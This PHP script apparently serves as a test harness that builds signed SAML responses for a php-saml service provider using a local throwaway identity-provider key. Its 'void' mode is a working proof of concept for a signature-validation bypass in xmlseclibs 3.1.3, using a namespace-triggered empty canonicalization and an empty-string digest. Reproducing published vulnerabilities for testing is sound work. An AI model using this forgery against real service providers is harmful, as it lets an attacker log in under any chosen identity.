<?php
// Build a SAML HTTP-POST Response signed with the throwaway IdP key, for the php-saml SP.
// MODE=genuine -> correctly enveloped-signed Assertion (digest over real exclusive-c14n). Conforming.
// MODE=void    -> "Golden" void-canonicalization Response (CVE-2025-66578 xmlseclibs, reached via php-saml;
//   GHSA-5j8p-438x-rgg5). xmlns:example="1" makes libxml2 exclusive-c14n of the signed Assertion return
//   false/"" ; the Assertion signature Reference DigestValue is sha256("") ; the SignedInfo is signed with
//   the trusted IdP key. xmlseclibs 3.1.3 computes the digest over "" -> accepts, 3.1.4 throws. Reconstruction
//   of d0ge/XSW + PortSwigger "Fragile Lock".
error_reporting(E_ERROR);  // silence the libxml C14N warnings on stderr
$mode = getenv('MODE'); $nameid = getenv('NAMEID'); $issuer = getenv('ISSUER');
$acs = getenv('ACS'); $aud = getenv('AUD'); $reqid = getenv('REQID');
$key = openssl_pkey_get_private(file_get_contents('/idp/idp.key'));
$certpem = file_get_contents('/idp/idp.crt');
$certb64 = preg_replace('/-----[^-]+-----|\s+/', '', $certpem);

$now = gmdate('Y-m-d\TH:i:s\Z');
$nb  = gmdate('Y-m-d\TH:i:s\Z', time()-300);
$na  = gmdate('Y-m-d\TH:i:s\Z', time()+600);
$aid = '_' . bin2hex(random_bytes(16));
$rid = '_' . bin2hex(random_bytes(16));
$irt = $reqid ? ' InResponseTo="'.$reqid.'"' : '';

function c14n_exc($node){ return $node->C14N(true, false); }  // exclusive, no comments

$claims = '<saml:Subject><saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">'.$nameid.'</saml:NameID>'
  .'<saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer"><saml:SubjectConfirmationData'.$irt
  .' NotOnOrAfter="'.$na.'" Recipient="'.$acs.'"/></saml:SubjectConfirmation></saml:Subject>'
  .'<saml:Conditions NotBefore="'.$nb.'" NotOnOrAfter="'.$na.'"><saml:AudienceRestriction><saml:Audience>'.$aud.'</saml:Audience></saml:AudienceRestriction></saml:Conditions>'
  .'<saml:AuthnStatement AuthnInstant="'.$now.'" SessionIndex="'.$aid.'"><saml:AuthnContext><saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:PasswordProtectedTransport</saml:AuthnContextClassRef></saml:AuthnContext></saml:AuthnStatement>';

$assertion_open = '<saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="'.$aid.'" Version="2.0" IssueInstant="'.$now.'"><saml:Issuer>'.$issuer.'</saml:Issuer>';

if ($mode === 'genuine') {
  $bare = $assertion_open . $claims . '</saml:Assertion>';
  $bd = new DOMDocument(); $bd->loadXML($bare);
  $digest = base64_encode(hash('sha256', c14n_exc($bd->documentElement), true));
  $resp_ns = 'xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion"';
} elseif ($mode === 'void') {
  $digest = base64_encode(hash('sha256', '', true));   // 47DEQpj8HBSa+/TImW+5JCeuQeRkm5NMpJWZG3hSuFU=
  $resp_ns = 'xmlns:example="1" xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion"';
} else { fwrite(STDERR, "unknown MODE\n"); exit(2); }

$signed_info = '<ds:SignedInfo xmlns:ds="http://www.w3.org/2000/09/xmldsig#"><ds:CanonicalizationMethod Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/><ds:SignatureMethod Algorithm="http://www.w3.org/2001/04/xmldsig-more#rsa-sha256"/><ds:Reference URI="#'.$aid.'"><ds:Transforms><ds:Transform Algorithm="http://www.w3.org/2000/09/xmldsig#enveloped-signature"/><ds:Transform Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/></ds:Transforms><ds:DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/><ds:DigestValue>'.$digest.'</ds:DigestValue></ds:Reference></ds:SignedInfo>';
$signature = '<ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#">'.$signed_info.'<ds:SignatureValue>__SV__</ds:SignatureValue><ds:KeyInfo><ds:X509Data><ds:X509Certificate>'.$certb64.'</ds:X509Certificate></ds:X509Data></ds:KeyInfo></ds:Signature>';

$assertion = $assertion_open . $signature . $claims . '</saml:Assertion>';
$resp = '<samlp:Response '.$resp_ns.' ID="'.$rid.'" Version="2.0" IssueInstant="'.$now.'" Destination="'.$acs.'"'.$irt.'><saml:Issuer>'.$issuer.'</saml:Issuer><samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status>'.$assertion.'</samlp:Response>';

// canonicalize the SignedInfo IN CONTEXT, exactly as the SP will, then sign it with the IdP key
$full = new DOMDocument(); $full->loadXML($resp);
$xp = new DOMXPath($full); $xp->registerNamespace('ds', 'http://www.w3.org/2000/09/xmldsig#');
$si = $xp->query('//ds:SignedInfo')->item(0);
$si_c14n = $si->C14N(true, false);
$sigval = '';
openssl_sign($si_c14n, $sigval, $key, OPENSSL_ALGO_SHA256);
echo base64_encode(str_replace('__SV__', base64_encode($sigval), $resp));
